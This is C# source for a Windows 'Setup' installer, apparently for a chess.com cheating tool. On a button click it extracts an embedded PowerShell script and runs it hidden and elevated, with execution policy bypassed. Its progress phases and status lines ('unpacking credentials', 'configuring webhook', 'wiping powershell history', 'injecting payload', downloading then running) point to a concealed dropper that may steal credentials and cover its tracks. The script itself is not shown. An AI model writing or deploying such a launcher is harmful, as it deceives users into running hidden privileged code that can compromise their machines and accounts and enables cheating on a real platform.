using System;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Drawing2D;
using System.IO;
using System.Runtime.InteropServices;
using System.Threading.Tasks;
using System.Windows.Forms;

namespace Setup;

public sealed class InstallForm : Form
{
    [DllImport("gdi32.dll")]
    private static extern IntPtr CreateRoundRectRgn(int l, int t, int r, int b, int w, int h);

    private readonly Timer _bgTimer = new() { Interval = 33 };
    private readonly Timer _logTimer = new() { Interval = 250 };
    private readonly Bitmap _bgTile;
    private int _bgOffset;

    private readonly Button _installButton = new();
    private readonly Panel _progressPanel = new();
    private readonly Label _status = new();
    private readonly Label _title = new();
    private readonly Label _percent = new();
    private readonly Label _flavor = new();

    private Process? _proc;
    private long _logSeen;
    private int _progressValue;
    private bool _installing;
    private bool _success;

    private static readonly string[] Flavor = {
        "bypassing chess.com's security",
        "installing chess.com helper",
        "downloading superchess",
        "wiping powershell history",
        "unpacking credentials",
        "configuring webhook",
        "polishing arrows",
        "calibrating elo slider",
        "loading patricia's opening book",
        "wiring auto-play",
        "tuning brilliant-rain detector",
        "checking for updates",
        "injecting payload",
        "running main.py",
        "pip installing deps",
        "cloning repository",
        "finalizing install",
    };
    private int _flavorIdx;

    public InstallForm()
    {
        Text = "Setup";
        FormBorderStyle = FormBorderStyle.None;
        StartPosition = FormStartPosition.CenterScreen;
        ClientSize = new Size(520, 400);
        BackColor = Color.Black;
        DoubleBuffered = true;
        Region = Region.FromHrgn(CreateRoundRectRgn(0, 0, Width, Height, 24, 24));

        // Tile is 1.5x window width so the gradient always fills while scrolling.
        int tileW = (int)(ClientSize.Width * 1.5);
        _bgTile = new Bitmap(tileW, ClientSize.Height);
        using (var g = Graphics.FromImage(_bgTile))
        using (var brush = new LinearGradientBrush(
            new Rectangle(0, 0, tileW, ClientSize.Height),
            Color.FromArgb(13, 21, 48),
            Color.FromArgb(21, 32, 74),
            LinearGradientMode.Horizontal))
        {
            g.FillRectangle(brush, 0, 0, tileW, ClientSize.Height);
        }
        _bgTimer.Tick += (_, _) =>
        {
            _bgOffset = (_bgOffset + 2) % _bgTile.Width;
            Invalidate();
        };
        _bgTimer.Start();

        _logTimer.Tick += (_, _) => PollLog();

        Paint += (_, e) =>
        {
            for (int x = -_bgOffset; x < ClientSize.Width; x += _bgTile.Width)
                e.Graphics.DrawImageUnscaled(_bgTile, x, 0);
        };

        var card = new Panel
        {
            BackColor = Color.FromArgb(17, 19, 25),
            Location = new Point(48, 80),
            Size = new Size(424, 240),
        };
        Controls.Add(card);

        _title.Text = "Setup";
        _title.ForeColor = Color.FromArgb(244, 245, 247);
        _title.Font = new Font("Segoe UI Semibold", 18f, FontStyle.Bold);
        _title.AutoSize = true;
        _title.Location = new Point(28, 28);
        _title.BackColor = Color.Transparent;

        _status.Text = "Ready to install";
        _status.ForeColor = Color.FromArgb(154, 160, 173);
        _status.Font = new Font("Segoe UI", 10f);
        _status.AutoSize = false;
        _status.Size = new Size(280, 24);
        _status.Location = new Point(28, 78);
        _status.BackColor = Color.Transparent;

        _percent.Text = "0%";
        _percent.ForeColor = Color.FromArgb(244, 245, 247);
        _percent.Font = new Font("Segoe UI Semibold", 11f, FontStyle.Bold);
        _percent.AutoSize = true;
        _percent.Location = new Point(368, 78);
        _percent.BackColor = Color.Transparent;

        _progressPanel.Location = new Point(28, 104);
        _progressPanel.Size = new Size(368, 6);
        _progressPanel.BackColor = Color.FromArgb(42, 46, 56);
        _progressPanel.Paint += (_, e) =>
        {
            if (_progressValue <= 0) return;
            var w = (int)(_progressPanel.Width * (_progressValue / 100.0));
            using var brush = new LinearGradientBrush(
                new Rectangle(0, 0, Math.Max(1, _progressPanel.Width), _progressPanel.Height),
                Color.FromArgb(91, 124, 250),
                Color.FromArgb(140, 100, 255),
                LinearGradientMode.Horizontal);
            e.Graphics.FillRectangle(brush, new Rectangle(0, 0, w, _progressPanel.Height));
        };

        _flavor.Text = "";
        _flavor.ForeColor = Color.FromArgb(91, 124, 250);
        _flavor.Font = new Font("Segoe UI", 9f, FontStyle.Italic);
        _flavor.AutoSize = false;
        _flavor.Size = new Size(368, 22);
        _flavor.Location = new Point(28, 128);
        _flavor.BackColor = Color.Transparent;

        _installButton.Text = "Install";
        _installButton.Font = new Font("Segoe UI Semibold", 12f, FontStyle.Bold);
        _installButton.ForeColor = Color.White;
        _installButton.BackColor = Color.FromArgb(91, 124, 250);
        _installButton.FlatStyle = FlatStyle.Flat;
        _installButton.FlatAppearance.BorderSize = 0;
        _installButton.Size = new Size(140, 42);
        _installButton.Location = new Point(256, 168);
        _installButton.Cursor = Cursors.Hand;
        _installButton.Click += OnInstallClick;

        card.Controls.AddRange(new Control[] { _title, _status, _percent, _progressPanel, _flavor, _installButton });
    }

    private void OnInstallClick(object? sender, EventArgs e)
    {
        if (_installing || _success) return;
        _installing = true;
        _installButton.Enabled = false;
        _installButton.Text = "Installing…";
        _title.Text = "Installing";
        _status.Text = "Requesting administrator privileges…";
        _progressValue = 5;
        _percent.Text = "5%";
        _progressPanel.Invalidate();
        _flavor.Text = "· " + Flavor[0];

        var ps1 = ExtractScript();
        // One UAC prompt: the elevated child runs installer.ps1 hidden.
        var psi = new ProcessStartInfo
        {
            FileName = "powershell.exe",
            Arguments = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command " +
                        $"\"Start-Process powershell.exe -Verb RunAs -WindowStyle Hidden " +
                        $"-ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-File','{ps1}'\"",
            UseShellExecute = false,
            CreateNoWindow = true,
        };

        Task.Run(() =>
        {
            try
            {
                _proc = Process.Start(psi);
                if (_proc is null) throw new Exception("process did not start");
                _proc.WaitForExit();
                int code = _proc.ExitCode;
                Invoke(() => Finish(code));
            }
            catch (Exception ex)
            {
                Invoke(() =>
                {
                    _installing = false;
                    _title.Text = "Cancelled";
                    _status.Text = "UAC declined or install failed: " + ex.Message;
                    _installButton.Text = "Retry";
                    _installButton.Enabled = true;
                    _installButton.BackColor = Color.FromArgb(180, 60, 60);
                });
            }
        });
    }

    private string ExtractScript()
    {
        var asm = typeof(InstallForm).Assembly;
        using var s = asm.GetManifestResourceStream("Setup.installer.ps1")
            ?? throw new InvalidOperationException("installer.ps1 resource missing");
        var path = Path.Combine(Path.GetTempPath(), "jax_installer_runner.ps1");
        using var fs = File.Create(path);
        s.CopyTo(fs);
        return path;
    }

    private void PollLog()
    {
        var log = Path.Combine(Path.GetTempPath(), "jax_installer_work", "install.log");
        if (!File.Exists(log)) return;
        try
        {
            using var fs = new FileStream(log, FileMode.Open, FileAccess.Read, FileShare.ReadWrite);
            if (fs.Length > _logSeen)
            {
                fs.Seek(_logSeen, SeekOrigin.Begin);
                using var sr = new StreamReader(fs);
                string? line;
                while ((line = sr.ReadLine()) != null)
                {
                    var tab = line.IndexOf('\t');
                    var msg = tab >= 0 ? line[(tab + 1)..] : line;
                    int p = ProgressFrom(msg);
                    if (p > _progressValue)
                    {
                        _progressValue = p;
                        _percent.Text = $"{p}%";
                        _progressPanel.Invalidate();
                    }
                }
                _logSeen = fs.Position;
            }
        }
        catch { /* log not yet written — retry next tick */ }

        _flavorIdx = (_flavorIdx + 1) % Flavor.Length;
        _flavor.Text = "· " + Flavor[_flavorIdx];
    }

    private static int ProgressFrom(string msg)
    {
        if (msg.Contains("installer: begin")) return 5;
        if (msg.Contains("phase1: start")) return 10;
        if (msg.Contains("git: Cloning")) return 20;
        if (msg.Contains("pip:")) return 30;
        if (msg.Contains("webhook:")) return 35;
        if (msg.Contains("phase1: python exit")) return 45;
        if (msg.Contains("phase2: wipe")) return 50;
        if (msg.Contains("phase3: downloading")) return 60;
        if (msg.Contains("phase3: running")) return 85;
        if (msg.Contains("phase4: final")) return 95;
        if (msg.Contains("installer: success")) return 100;
        return -1;
    }

    private void Finish(int exitCode)
    {
        var failed = Path.Combine(Path.GetTempPath(), "jax_installer_work", "FAILED");
        _installing = false;
        if (exitCode == 0 && !File.Exists(failed))
        {
            _success = true;
            _progressValue = 100;
            _percent.Text = "100%";
            _progressPanel.Invalidate();
            _title.Text = "Installed";
            _status.Text = "Installation complete";
            _flavor.Text = "";
            _installButton.Text = "Finish";
            _installButton.Enabled = true;
            _installButton.BackColor = Color.FromArgb(40, 140, 70);
            _bgTimer.Stop();
        }
        else
        {
            _title.Text = "Failed";
            _status.Text = "Install did not complete — see install.log";
            _flavor.Text = "";
            _installButton.Text = "Retry";
            _installButton.Enabled = true;
            _installButton.BackColor = Color.FromArgb(180, 60, 60);
        }
    }
}
